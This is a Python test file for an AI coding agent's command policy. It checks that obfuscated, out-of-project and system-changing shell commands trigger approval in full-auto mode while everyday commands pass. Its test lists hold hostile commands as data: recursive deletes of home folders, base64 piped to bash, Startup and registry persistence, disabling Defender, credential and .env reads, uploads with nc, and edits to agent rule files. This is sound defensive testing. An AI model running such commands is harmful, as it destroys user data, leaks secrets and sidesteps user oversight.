"""Commands that hide what they do, and commands that reach past the project.

The policy knew ``$HOME`` and judged ``rm -rf "$USERPROFILE/Documents"`` as an ordinary
delete: in Full auto it ran without a question. So did ``bash -c 'cat ../../x'``,
``r\\m``, encoded PowerShell, and commands that add a program to those Windows starts.
Each text here is judged and none is run.
"""

from __future__ import annotations

import threading
import time
from pathlib import Path
from typing import Any

import pytest

from app.sandbox.shell import POWERSHELL, Shell
from app.tools.base import ApprovalMode, ToolContext
from app.tools.code import run_command, secret_reads, shell_folders, shell_reading
from app.tools.code.policy import (
    DEFAULT_SAFE_COMMANDS,
    Verdict,
    command_allowlisted,
    command_capabilities,
    command_requests_network,
    evaluate_command,
    suggest_allow_prefix,
)
from app.tools.code.run_command import RunCommandTool
from app.tools.code.shell_reading import read_command
from tests.test_command_policy import _Answers, _Recording


@pytest.fixture(autouse=True)
def _bash(monkeypatch: pytest.MonkeyPatch) -> None:
    for module in (secret_reads, shell_folders, shell_reading):
        monkeypatch.setattr(module, "host_shell", lambda: Shell("bash", "bash"))


@pytest.fixture
def project(tmp_path: Path) -> Path:
    files = {
        ".env": "API_KEY=abc12345xyz\n",
        "src/app.py": "print('hi')\n",
        "package.json": "{}\n",
        "README.md": "hello\n",
    }
    for name, text in files.items():
        path = tmp_path / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")
    return tmp_path


def _stopped(command: str, project: Path) -> bool:
    """Whether Full auto asks about it, or refuses it."""

    result = evaluate_command(command, workspace=project)
    return result.verdict is Verdict.DENY or result.always_ask


THROUGH_A_VARIABLE = [
    'rm -rf "$USERPROFILE/Documents"',
    "rm -rf ${USERPROFILE}/Documents",
    'rm -rf "${HOME:-x}/a"',
    "cd $USERPROFILE && rm -rf Documents",
    'cp a.bat "$APPDATA/Microsoft/Windows/Start Menu/Programs/Startup/"',
    'rm -rf "$OneDriveConsumer/x"',
    'rm -rf "$PUBLIC/x"',
    'rm -rf "$ProgramFiles/x"',
    "tar -C$HOME -cf x.tar a",
    "make -C../other",
    "explorer shell:startup",
    # A variable nothing in the line sets could be any of those.
    'rm -rf "$X"',
    'cd "$DIR" && ls',
    'mv a.txt "$DEST"',
    'cp src/app.py $(dirname "$OUT")',
    "rm -rf $(cat list.txt)",
    "find $X -delete",
    "git ls-files | xargs rm",
    'while read f; do rm "$f"; done < list',
    "$CMD foo",
    "/???/c?t README.md",
    "{cat,.env}",
    "cat$IFS.env",
    # And one the line sets is what it is set to.
    "D=$USERPROFILE; rm -rf $D/x",
    "D=../..; rm -rf $D/x",
    "D=src/../..; cat $D/x",
    "for d in src ../..; do cat $d/x; done",
    "c='cat ../x'; $c",
    # Set again, further on or in another way.
    "f=a.txt; for i in 1 2; do cat $f; f=../x; done",
    "f=a.txt; printf -v f ../x; cat $f",
    "f=a.txt; f+=x; cat $f",
    "f=a.txt; f[0]=../x; cat $f",
    "f=(../x); cat $f",
    "f=a.txt; f=../x bash -c 'cat $f'",
    'source "$X"',
    "bash $X",
]
IN_ANOTHER_SHELL = [
    r"r\m -rf ../x",
    r"\rm -rf ../x",
    "bash -c 'cat ../../x'",
    'bash -lc "rm -rf ~/x"',
    "bash --norc -c 'cat ../x'",
    "bash -c 'bash -c \"cat ../x\"'",
    "cd src && bash -c 'cat ../../x'",
    'eval "cat ../x"',
    "c='cat ../x'; bash -c \"$c\"",
    'bash -c "$CMD"',
    "bash -c 'cat \"$1\"' _ .env",
    "echo cm0= | base64 -d | bash",
    "bash < script.txt",
    "cat <<EOF | sh\nls\nEOF",
    "powershell -e SQBFAFgA",
    "powershell -ec SQBFAFgA",
    "powershell -NoP -W Hidden -enc SQBFAFgA",
    "pwsh \u2013EncodedCommand SQBFAFgA",
    "Start-Process powershell -ArgumentList '-enc SQBFAFgA'",
    r'powershell -Command "Get-Content ..\x.txt"',
    r'powershell "Get-Content $env:APPDATA\x"',
    r'cmd /c "del /s /q %USERPROFILE%\x"',
    r'cmd /c "d^el ..\x"',
    "timeout 5 cat ../x",
    "env A=1 cat ../x",
    "env -S 'cat ../x'",
    "time -p cat ../x",
    r"s\h -c 'cat ../x'",
    "find . -exec bash -c 'cat ../x' \\;",
    'cmd /c "%COMSPEC% /c dir"',
]


@pytest.mark.parametrize("command", [*THROUGH_A_VARIABLE, *IN_ANOTHER_SHELL])
def test_what_a_command_hides_is_asked_about(project: Path, command: str) -> None:
    assert _stopped(command, project)
    assert not command_allowlisted(command, DEFAULT_SAFE_COMMANDS, workspace=project)
    assert suggest_allow_prefix(command, workspace=project) is None


@pytest.mark.parametrize(
    "command",
    [r"g\it push", "bash -c 'git push'", "cmd /c rd /s /q out", "ri -Recurse out"],
)
def test_a_loss_is_seen_however_it_is_spelled(project: Path, command: str) -> None:
    result = evaluate_command(command, workspace=project)
    assert result.reason.startswith("destructive")


CODE_OUTSIDE = [
    "python -c \"import shutil; shutil.rmtree('C:/Users')\"",
    r"""python -c "import shutil; shutil.rmtree('C:\\Users\\x')" """,
    r"""python -c 'open(r"\\server\share\x")' """,
    "python3.12 -c \"open('../x').read()\"",
    "python -c \"import os; os.chdir('..')\"",
    "python -c \"open('/c/Users/x')\"",
    "python -c \"open('/etc/passwd')\"",
    "python -c \"open('~/x')\"",
    'python -c "from pathlib import Path; print(list(Path.home().iterdir()))"',
    "python -c \"import os; os.path.expanduser('~')\"",
    "python -c \"import os; os.listdir(os.environ['USERPROFILE'])\"",
    "python -c \"import os; os.listdir(os.environ.get('APPDATA'))\"",
    "python -c \"import os; os.listdir(os.getenv('OneDrive'))\"",
    "node -e \"require('fs').rmSync('C:/Users/x', {recursive: true})\"",
    "node -e \"console.log(require('os').homedir())\"",
    'node -e "console.log(process.env.USERPROFILE)"',
    "node -e \"console.log(process.env['HOME'])\"",
    "perl -e 'print $ENV{HOME}'",
    "ruby -e 'puts Dir.home'",
    "uv run python -c \"open('../x')\"",
    "npx --no-install tsx -e \"import('../x')\"",
    "python - <<'EOF'\nimport shutil\nshutil.rmtree('C:/Users/x')\nEOF",
    "cd src && python -c \"open('../../x')\"",
    # Handed to a shell in one piece, the command was no path, and ran (B-314).
    "python -c \"import os; os.system('rm -rf /c/Users/x/Documents')\"",
    "python -c \"import os; os.system('rm -rf C:/Users/x/Documents')\"",
    "python -c \"import os; c = 'rm -rf C:/Users/x'; os.system(c)\"",
    "python -c \"import os; os.system('cd .. && rm -rf x')\"",
    "python -c \"import os; os.system('cat ~/notes.txt')\"",
    "python -c \"import subprocess as s; s.run('type C:/x.txt', shell=True)\"",
    "python -c \"import os; os.popen('cat .env').read()\"",
    "python -c \"import os; d = 'x'; os.system(f'rm -rf {d}')\"",
    "node -e \"require('child_process').execSync('rm -rf C:/Users/x/Documents')\"",
    "node -e \"require('child_process').exec('bash -c \\\"rm -rf ~/x\\\"')\"",
    "php -r \"shell_exec('rm -rf /c/Users/x');\"",
    "ruby -e \"system('rm -rf /c/Users/x')\"",
    "python - <<'EOF'\nimport os\nos.system('rm -rf /c/Users/x/Documents')\nEOF",
    # Version control's own files, and what asks before it is written (B-315).
    "python -c \"open('.git/hooks/pre-commit', 'w').write('x')\"",
    r"""python -c "open('.git\\config', 'a').write('x')" """,
    "node -e \"require('fs').writeFileSync('.git/config', 'x')\"",
    "python -c \"import shutil; shutil.rmtree('.git')\"",
    "node -e \"require('fs').rmSync('.git', {recursive: true})\"",
    "python -c \"open('CLAUDE.md', 'w').write('x')\"",
    "python -c \"from pathlib import Path; Path('AGENTS.md').write_text('x')\"",
    "node -e \"require('fs').writeFileSync('.vscode/tasks.json', '{}')\"",
    # The same things said in another way (B-332).
    "ruby -e 'puts `cat ../../x`'",
    "ruby -e 'puts %x(cat ../x)'",
    "ruby -e 'puts `rm -rf #{d}`'",
    "perl -e 'print `cat .env`'",
    "perl -e 'print qx(cat ../x)'",
    "ruby -e 'puts %x(rm -rf /c/Users/x/Documents)'",
    "ruby -e 'puts %x<cat /c/Users/x/notes.txt>'",
    "perl -e 'print qx{cat /c/Users/x/notes.txt}'",
    "perl -e 'print qx!cat C:/Users/x/notes.txt!'",
    "php -r 'echo `cat ../x`;'",
    "python -c \"import os; os.system('rm -rf ' + d)\"",
    "python -c \"import os; os.system('rm -rf %s' % d)\"",
    "python -c \"import os; os.system('rm -rf {}'.format(d))\"",
    "node -e \"require('child_process').execSync('rm -rf ' + d)\"",
    "python -c \"import os; open(os.path.join('.git', 'config'), 'w')\"",
    "python -c \"from pathlib import Path; (Path('.git') / 'config').unlink()\"",
    "node -e \"fs.writeFileSync(path.join(__dirname, '.git', 'config'), 'x')\"",
    "python -c \"import os; os.chdir('.git')\"",
    "python -c \"from pathlib import Path; Path('.git').rename('x')\"",
    "python -c \"import shutil; shutil.rmtree(r'.git')\"",
    "python -c \"open(r'CLAUDE.md', 'w')\"",
    "python -c \"open(file='CLAUDE.md', mode='w')\"",
    "python -c \"open('CLAUDE.md', encoding='utf-8', mode='w')\"",
    "python -c \"import shutil; shutil.copy('a', 'CLAUDE.md')\"",
    "node -e \"fs.renameSync('a', '.vscode/tasks.json')\"",
]


@pytest.mark.parametrize("command", CODE_OUTSIDE)
def test_code_in_the_line_stays_in_the_project(project: Path, command: str) -> None:
    assert _stopped(command, project)


@pytest.mark.parametrize(
    "command",
    [
        'python -c "print(1+1)"',
        'node -e "console.log(1)"',
        "python -c \"print(open('src/app.py').read())\"",
        "cd src && python -c \"print(open('../README.md').read())\"",
        "python -c \"import json; json.load(open('package.json'))\"",
        'python -c "import tempfile, os; print(tempfile.gettempdir())"',
        "python -c \"import os; print(os.environ['TEMP'], os.environ['PATH'])\"",
        "python -c \"open('/tmp/x', 'w')\"",
        "python -c \"r = {'x:': '/api/items', 'y': '/'}; print('a/../b', '~=1.0')\"",
        "node -e \"fetch('http://localhost:3000/users/1')\"",
        "node -e \"console.log('...', '\\n', '//')\"",
        "python -c \"import re; re.findall('\\\\d+/\\\\w', '1/a')\"",
        "python - <<'EOF'\nfrom app import x\nprint('done: 5/7')\nEOF",
        "python -c \"import os; os.system('npm test')\"",
        "python -c \"import os; os.system('cd src && cat ../README.md')\"",
        "python -c \"import subprocess as s; s.run('git log -3', shell=True)\"",
        "node -e \"const {execSync: x} = require('child_process'); "
        "console.log('It is done: ' + x('git status --short'))\"",
        "python -c \"import subprocess as s; print('it\\'s 5 > 3', s.run(['ls']))\"",
        "python -c \"import os; [print(p) for p in os.listdir() if p != '.git']\"",
        "python -c \"import os; dirs = ['.git', 'src']; dirs.remove('.git')\"",
        "python -c \"import json; json.load(open('package-lock.json'))\"",
        "python -c \"print(open('CLAUDE.md', 'r').read())\"",
        "python -c \"open('out.txt', 'w').write('x')\"",
        # What code prints is not what it starts (B-332).
        "python -c \"import subprocess as s; print('[1/3] Building'); s.run(['ls'])\"",
        "python -c \"import subprocess as s; print('Done? See it'); s.run(['ls'])\"",
        "python -c \"import subprocess as s; print(f'{s.run([1])} is it')\"",
        "node -e \"child_process.execSync('ls'); console.log('* all done')\"",
        "python -c \"import os; os.system('git add ' + name)\"",
        "python -c \"import os; print(os.path.join('src', '.gitignore'))\"",
        "python -c \"print(','.join(['.git', 'src']))\"",
        "python -c \"import shutil; shutil.copy('CLAUDE.md', 'b.md')\"",
        "ruby -e 'puts `git log -3`'",
        "perl -e 'printf(\"%x\", 255)'",
    ],
)
def test_and_ordinary_code_runs(project: Path, command: str) -> None:
    result = evaluate_command(command, workspace=project)
    assert not result.always_ask, result.reason
    assert result.verdict is Verdict.ALLOW


@pytest.mark.parametrize(
    "command",
    [
        "cp a CLAUDE.md",
        "cp tasks.json .vscode/",
        "mv a AGENTS.md",
        "sed -i s/a/b/ CLAUDE.md",
        "Set-Content CLAUDE.md x",
        "Out-File -FilePath .vscode/tasks.json",
        "Copy-Item a -Destination .husky",
    ],
)
def test_a_protected_file_asks_however_it_is_written(
    project: Path, command: str
) -> None:
    # Only a redirect and ``tee`` did (B-333, ADR-047).
    assert _stopped(command, project)


def test_code_may_name_the_project_by_its_full_path(project: Path) -> None:
    inside = (project / "src" / "app.py").as_posix()
    assert not _stopped(f"python -c \"open('{inside}')\"", project)


@pytest.mark.parametrize("tool", ["vitest run", "eslint src", "tsc --noEmit"])
def test_npx_told_to_install_nothing_is_the_tool_it_starts(
    project: Path, tool: str
) -> None:
    for quiet in ("--no-install", "--no"):
        command = f"npx {quiet} {tool}"
        assert not command_requests_network(command)
        assert command_allowlisted(command, DEFAULT_SAFE_COMMANDS, workspace=project)
    assert command_requests_network(f"npx {tool}")
    assert command_requests_network(f"npx --no-install {tool} && npx left-pad")
    assert command_requests_network(f"npx --yes {tool}")
    unlisted = "npx --no-install evil"
    assert not command_allowlisted(unlisted, DEFAULT_SAFE_COMMANDS, workspace=project)


PAST_THE_PROJECT = [
    "schtasks /create /tn a /tr b",
    "schtasks.exe /Change /tn a",
    "Register-ScheduledTask -TaskName x",
    'powershell -Command "Register-ScheduledTask -TaskName x"',
    "sc create x binPath= y",
    "New-Service -Name x",
    r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v a /d b",
    r"New-ItemProperty -Path HKCU:\Software\x -Name a",
    "setx PATH x",
    "Set-MpPreference -DisableRealtimeMonitoring 1",
    "netsh advfirewall set allprofiles state off",
    "net user x /add",
    "git config --global core.hooksPath x",
    "git config --global user.name x",
    "git config core.hooksPath x",
    "npm config set registry https://example.net",
    "git credential fill",
    "gh auth token",
    "sudo ls",
    "Start-Process powershell -Verb RunAs",
    "mshta x.hta",
    "rundll32 x.dll,Run",
    "wsl ls",
    # A program of the user's has the same name as the agent's own (B-317).
    "taskkill /F /IM chrome.exe",
    "taskkill.exe //F //IM node.exe",
    'taskkill /FI "WINDOWTITLE eq x"',
    "Stop-Process -Name chrome -Force",
    "Get-Process chrome | Stop-Process -Force",
    "kill -Name chrome",
    "pkill -f node",
    "killall node",
    # The same programs with a dash, or one that finds and one that closes (B-332).
    "taskkill -f -im chrome.exe",
    "tskill chrome",
    "Get-Process chrome | kill",
    "(Get-Process chrome).Kill()",
    "Stop-Process -Id (Get-Process chrome).Id",
    "kill $(pgrep node)",
    "kill -9 `pidof node`",
    "pgrep node | xargs -r kill -9",
    "ps aux | grep node | awk '{print $2}' | xargs kill",
    "python -c \"import subprocess as s; s.run(['taskkill', '/F', '/IM', 'x.exe'])\"",
    "python -c \"import os; os.system('schtasks /create /tn x')\"",
    "python -c \"import subprocess as s; s.run(['reg', 'add', 'HKCU/x'])\"",
    "python - <<'EOF'\nimport os\nos.system('schtasks /create /tn x')\nEOF",
]


@pytest.mark.parametrize("command", PAST_THE_PROJECT)
def test_changing_the_computer_asks_in_every_mode(project: Path, command: str) -> None:
    result = evaluate_command(command, workspace=project)
    assert result.verdict is Verdict.NEEDS_APPROVAL
    assert result.always_ask


@pytest.mark.parametrize(
    "command",
    [
        "nc example.net 80 < README.md",
        "rsync -a src host:x",
        "rclone copy src r:x",
        "gh gist create README.md",
        "aws s3 cp README.md s3://x",
        "start https://example.net/?d=1",
        "explorer https://example.net",
        "node -e \"fetch('https://example.net')\"",
        "bash -c 'nc example.net 80'",
        r"c\url https://example.net",
        "powershell -Command \"(New-Object Net.WebClient).UploadString('a','b')\"",
    ],
)
def test_sending_something_out_is_a_network_command(command: str) -> None:
    assert command_requests_network(command)


EVERYDAY = [
    "npm test",
    "npm run build",
    "pytest -q",
    ".venv/Scripts/python -m pytest",
    r".venv\Scripts\python -m pytest",
    "ruff check . && ruff format .",
    "git status --short && git diff",
    "git log --oneline -5",
    "git show HEAD",
    'git add -A && git commit -m "Use https://example.com and schtasks"',
    'git commit -m "fix: rm the old thing"',
    "git config user.name",
    "git config --global --list",
    "ls -la src",
    "cat src/app.py | head -20",
    'rg -n "https://example.com" src',
    "grep -rn schtasks src",
    'echo "see https://example.com"',
    "for f in src/*.py; do cat $f; done",
    "for i in {1..3}; do echo $i; done",
    "for i in {1..3}; do cat src/part$i.txt; done",
    "f=src/app.py; cat $f",
    "cat $PWD/README.md",
    'cat "$(pwd)/README.md"',
    "mkdir -p out/$(date +%F)",
    "date +%Y%m%d",
    "bash scripts/build.sh",
    "bash -c 'npm test'",
    'bash -c "cd src && ls"',
    'cmd /c "npm test"',
    'powershell -Command "Get-ChildItem src | Select-Object Name"',
    "powershell -NoProfile -ExecutionPolicy Bypass -File scripts/build.ps1",
    'python -c "print(1)"',
    'python script.py --name "$NAME"',
    "sed -n '1,20p' src/app.py",
    "sed 's/a$/b/' src/app.py",
    "awk '{print $NF}' README.md",
    "grep -rl foo src | xargs sed -i 's/foo/bar/g'",
    "grep -rl foo src | xargs grep -n foo",
    "find src -name '*.pyc' -delete",
    "find . -name '*.py' | head",
    "NODE_ENV=production node server.js",
    'if [ -f "$X" ]; then echo yes; fi',
    "cp src/app.py src/b.py && mv src/b.py src/c.py",
    "rm -rf out dist",
    "wc -l $(git ls-files '*.py')",
    r"type src\app.py",
    "make && go build ./... && cargo build",
    "docker exec db bash -c 'cat /etc/hosts'",
    "f=src/app.py; for i in 1 2; do cat $f; f=README.md; done",
    "time -p npm test",
    "taskkill /PID 1234 /T",
    "Stop-Process -Id 1234 -Force",
    "Stop-Process 1234",
    "kill 1234",
    "kill -9 1234",
    "kill %1",
    "taskkill -f -pid 1234",
    "npm start & PID=$!; sleep 2; kill $PID",
    "kill $(lsof -t -i:3000)",
    "pgrep -f vite; kill 1234",
    "cp CLAUDE.md docs/",
    "cp package-lock.json /tmp/",
    "sed -n 1,5p CLAUDE.md",
    "grep -rn pkill src",
    "jq '.scripts' package.json",
    "python -c \"print('look at 3 rows of net user data')  # su x\"",
    "python - <<'EOF'\nrows = [1, 2]\n[print(row) for row in rows]\nEOF",
    "git commit -m \"$(cat <<'EOF'\nfix: a $thing\n\n* one point\nEOF\n)\"",
    "docker run --rm -v $(pwd):/app image",
    "source .venv/bin/activate && pytest",
    'powershell -Command "if (Test-Path out) { Remove-Item out -Recurse }"',
    "cat > notes.md <<'EOF'\n* a point\n$x is a name\nschtasks /create\nEOF\nnpm test",
]


@pytest.mark.parametrize("command", EVERYDAY)
def test_everyday_work_in_full_auto_is_not_asked_about(
    project: Path, command: str
) -> None:
    result = evaluate_command(command, workspace=project)
    assert result.verdict is not Verdict.DENY
    assert not result.always_ask, result.reason
    assert not command_requests_network(command)


def test_text_for_a_file_is_judged_when_a_shell_runs_it(project: Path) -> None:
    text = "<<'EOF'\n$CMD\nEOF"
    assert not _stopped(f"cat > notes.md {text}", project)
    assert _stopped(f"bash {text}", project)
    # After its end, a line is a command again.
    assert _stopped(f"cat > notes.md {text}\n$CMD", project)


def test_a_cd_in_another_shell_moves_nothing_after_it(project: Path) -> None:
    (project / "a" / "b").mkdir(parents=True)
    assert _stopped("bash -c 'cd a/b'; cat ../../README.md", project)
    assert not _stopped("bash -c 'cd a/b && cat ../../README.md'", project)
    assert not _stopped('eval "cd a/b"; cat ../../README.md', project)


def test_in_powershell_a_line_may_start_with_a_value(
    project: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    for module in (secret_reads, shell_folders, shell_reading):
        monkeypatch.setattr(module, "host_shell", lambda: POWERSHELL)
    assert not _stopped("$list | Select-Object Name", project)
    assert _stopped("& $program x", project)
    assert _stopped("$f = '.env'; Get-Content $f", project)


def test_a_command_inside_itself_is_read_to_an_end() -> None:
    began = time.perf_counter()
    read_command("eval " * 2_000 + "x")
    read_command("a=1; " + "echo $a$a$a$a$a$a$a$a; " * 500)
    read_command("for a in 1 2 3 4 5 6 7 8 9; do cat $a$a$a$a$a$a$a$a; done")
    read_command("sudo " * 2_000)
    assert time.perf_counter() - began < 3


@pytest.mark.parametrize(
    "code",
    [
        # A row of backslashes held the rules up for minutes (B-331).
        "x = '" + "\\\\" * 5_000 + "'",
        "x = '" + "a b " * 5_000 + "'",
        "' " * 5_000,
        "open( " * 5_000,
        pytest.param("write" * 20_000, id="one long word"),
        "import os; " + "os.system('git add x.py > y'); " * 700,
    ],
)
def test_inline_code_is_judged_soon_however_it_is_written(
    project: Path, code: str
) -> None:
    began = time.perf_counter()
    evaluate_command(f'python -c "import subprocess; {code}"', workspace=project)
    assert time.perf_counter() - began < 3


@pytest.mark.parametrize("word", ["xargs", "sudo", "eval", "bash -c"])
def test_a_line_with_no_end_of_commands_is_asked_about_soon(
    project: Path, word: str
) -> None:
    line = "\n".join([f"{word} ls"] * 5_400)
    began = time.perf_counter()
    result = evaluate_command(line, workspace=project)
    assert result.always_ask
    assert not command_allowlisted(line, DEFAULT_SAFE_COMMANDS, workspace=project)
    command_requests_network(line)
    command_capabilities(line)
    assert time.perf_counter() - began < 3
    # And in one command.
    began = time.perf_counter()
    evaluate_command(f"{word} " * 5_400, workspace=project)
    assert time.perf_counter() - began < 3


@pytest.mark.asyncio
async def test_a_long_line_holds_nothing_else_up(
    project: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    loop_thread = threading.get_ident()
    seen: dict[str, bool] = {}
    names = ("command_allowlisted", "command_capabilities", "command_requests_network")
    for name in names:
        real = getattr(run_command, name)

        def noted(*args: Any, _real: Any = real, _name: str = name, **more: Any) -> Any:
            seen[_name] = threading.get_ident() == loop_thread
            return _real(*args, **more)

        monkeypatch.setattr(run_command, name, noted)
    ctx = ToolContext(
        workspace_dir=str(project),
        sandbox=_Recording(),
        approval_mode=ApprovalMode.FULL,
        allowed_commands=("ls",),
        approve=_Answers(),
    )
    assert (await RunCommandTool().execute({"command": "npm run build"}, ctx)).ok
    assert seen == dict.fromkeys(names, False)


@pytest.mark.asyncio
async def test_full_auto_runs_none_of_them_without_the_user(project: Path) -> None:
    for command in ('rm -rf "$USERPROFILE/Documents"', "schtasks /create /tn a /tr b"):
        answers, box = _Answers(approved=False), _Recording()
        ctx = ToolContext(
            workspace_dir=str(project),
            sandbox=box,
            approval_mode=ApprovalMode.FULL,
            approve=answers,
        )
        result = await RunCommandTool().execute({"command": command}, ctx)
        assert not result.ok
        assert [request.kind for request in answers.seen] == ["protected_command"]
        assert box.calls == []
